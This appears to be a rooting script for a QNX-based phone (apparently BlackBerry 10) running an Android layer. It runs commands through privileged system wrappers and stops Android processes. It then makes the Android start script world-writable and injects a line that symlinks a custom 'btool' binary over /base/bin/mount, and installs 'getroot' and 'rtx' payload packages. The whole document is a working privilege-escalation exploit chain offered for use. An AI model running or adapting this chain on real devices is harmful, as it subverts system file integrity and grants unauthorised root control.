#!/bin/sh

# --- Configuration & Paths ---
readonly UPD_DIR="/var/android/"
readonly INST_BASE="/var/rootdata/"
readonly ANDROID_PLAYER="sys.android.gYABgKAOw1czN6neiAT72SGO.ns"
readonly SCRIPT_PATH="/apps/${ANDROID_PLAYER}/native/scripts/"
readonly START_SCRIPT="start-android-core.sh"
readonly LOCK_FILE="/tmp/root_install.lock"
readonly LOG_FILE="/tmp/root_install.log"

# --- Logging Setup ---
echo "--- Script started at $(date) ---" > "$LOG_FILE"

log() {
    typeset msg="$(date '+%Y-%m-%d %H:%M:%S') - $1"
    print "$msg"
    print "$msg" >> "$LOG_FILE"
}

# Wrapper to run commands via privileged utilities
run_as() {
    typeset wrapper="$1"
    shift
    log "Executing via $wrapper..."
    $wrapper <<EOF >> "$LOG_FILE" 2>&1
$@
exit
EOF
}

# --- Utility Functions ---

# Count processes owned by android_* users via /proc metadata
count_android_procs() {
    # Check owner of 'as' (address space) files to identify android processes
    ls -ld /proc/[0-9]*/as 2>/dev/null | grep -c " android_"
}

# Control Android system state (start/stop)
manage_android() {
    case "$1" in
    start)
        # Trigger launch to force registration update
        run_as g_nto "qwaitfor /pps/services/launcher/control 60; print \"msg::start\ndat::${ANDROID_PLAYER},ORIENTATION=0\nid::blah\" > /pps/services/launcher/control"
        log "Waiting for device nodes..."
        # Wait for lowmemorykiller to ensure Android kernel is ready
        qwaitfor /dev/android/lowmemorykiller 60
        ;;
    stop)
        log "Stopping Android services..."
        # Use privileged wrappers to signal init and other services
        run_as __android_root "
            [ -f /dev/android/lowmemorykiller ] && echo shrink:-20 > /dev/android/lowmemorykiller
            sleep 1
            slay -f init
        "
        run_as __android_system "slay -f shrimp"
        ;;
    esac
}

# Ensure all android processes are terminated (with retry limit)
wait_android_terminate() {
    typeset max_retries=${1:-30}
    typeset count=0
    typeset ttt=$(count_android_procs)

    while [ "$ttt" -gt 0 ] && [ "$count" -lt "$max_retries" ]; do
        log "Found $ttt active Android processes. Sending stop command... (Attempt $((count + 1))/$max_retries)"
        manage_android stop
        sleep 1
        count=$((count + 1))
        ttt=$(count_android_procs)
    done

    if [ "$ttt" -eq 0 ]; then
        log "All Android processes confirmed stopped."
        return 0
    else
        log "Error: Timed out waiting for Android processes to terminate ($ttt remaining)."
        return 1
    fi
}

# Ensure all android processes are started (with retry limit)
wait_android_start() {
    typeset max_retries=${1:-30}
    typeset count=0
    typeset ttt=$(count_android_procs)

    while [ "$ttt" -eq 0 ] && [ "$count" -lt "$max_retries" ]; do
        log "Found $ttt active Android processes. Sending start command... (Attempt $((count + 1))/$max_retries)"
        manage_android start
        sleep 1
        count=$((count + 1))
        ttt=$(count_android_procs)
    done

    if [ "$ttt" -gt 0 ]; then
        log "All Android processes confirmed started."
        return 0
    else
        log "Error: Timed out waiting for Android processes to start."
        return 1
    fi
}

# --- Main Logic ---

# Check for active lock to prevent concurrent runs
if [[ -f "$LOCK_FILE" ]]; then
    log "CRITICAL: Lock file exists. Script execution aborted."
    exit 1
fi
touch "$LOCK_FILE"

# Clean up lock file on any exit signal
trap 'rm -f "$LOCK_FILE"; log "Script finished. Lock removed."; echo "--- End of Log ---" >> "$LOG_FILE"' EXIT
INSTALLER_PPS="/pps/system/installer/upd/current/"

# --- Package Installation ---
if [ ! -e "$INST_BASE"/term49.installed ]; then
    BAR_FILE="$INST_BASE"/Term49.bar
    JOB_FILE=${INSTALLER_PPS}/job.${BAR_FILE##*/}
    print "action::install\npackage_location::${BAR_FILE}\nextras::" > "${JOB_FILE}"
    touch "$INST_BASE"/term49.installed
fi

BAR_FILE="/var/android/getroot"
JOB_FILE=${INSTALLER_PPS}/job.${BAR_FILE##*/}

cp -R /var/android/recovery ${BAR_FILE}

print "action::install_apk\npackage_location::${BAR_FILE}\nextras::source::apk">${JOB_FILE}

# wait for mount
while [ ! -f "/base/bin/g_nto" ]; do
    sleep 1
done

# Initialize backup of the system start script
log "Ensuring backup directory exists..."
mkdir -p "${INST_BASE}backup" && chmod 777 "${INST_BASE}backup"
run_as __apps "[ ! -f \"${INST_BASE}backup/${START_SCRIPT}\" ] && cp \"${SCRIPT_PATH}${START_SCRIPT}\" \"${INST_BASE}backup/${START_SCRIPT}\" && echo 'Backup created successfully.'"

wait_android_start
# Terminate to apply changes during next start
sleep 3
wait_android_terminate

log "Phase: Injecting custom logic into ${START_SCRIPT}"
run_as __apps "
    chmod 777 \"${SCRIPT_PATH}${START_SCRIPT}\"
    # Create new script with symlink payload and original content appended
    print \"#!/bin/sh\nln -sPf /apps/${ANDROID_PLAYER}/native/system/xbin/btool /base/bin/mount\n\" > \"${SCRIPT_PATH}${START_SCRIPT}\"
    cat \"${INST_BASE}backup/${START_SCRIPT}\" >> \"${SCRIPT_PATH}${START_SCRIPT}\"
"

# Trigger app to execute injected symlink logic
log "Launching android to verify injection..."
wait_android_start

log "Phase: Restoring original script..."
run_as __apps "cp -f \"${INST_BASE}backup/${START_SCRIPT}\" \"${SCRIPT_PATH}${START_SCRIPT}\""

BAR_FILE="/var/android/rtx"
JOB_FILE=${INSTALLER_PPS}/job.${BAR_FILE##*/}

cp -R /var/android/rt ${BAR_FILE}

print "action::install_apk\npackage_location::${BAR_FILE}\nextras::source::apk">${JOB_FILE}

log "SUCCESS: All operations completed."